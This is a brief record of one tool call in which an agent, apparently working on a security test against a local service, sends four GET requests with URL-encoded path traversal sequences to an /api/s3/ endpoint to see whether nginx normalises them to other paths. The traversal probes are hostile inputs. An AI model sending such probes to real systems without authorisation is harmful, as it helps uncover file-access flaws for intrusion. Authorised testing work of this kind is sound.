# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"up_team","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2fteam"},"reason":"判断 nginx 是否归一化到 /team","tool_name":"do_http_request"},{"identifier":"up_root","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2f"},"reason":"判断是否归一化到站点根","tool_name":"do_http_request"},{"identifier":"up_favicon","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2ffavicon.ico"},"reason":"判断是否归一化到静态 favicon","tool_name":"do_http_request"},{"identifier":"self_img_up2back","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/gold%2f..%2f..%2ffront_image_1.jpeg"},"reason":"目录穿越归一化对照","tool_name":"do_http_request"}],"identifier":"normalization_discriminator"}
```

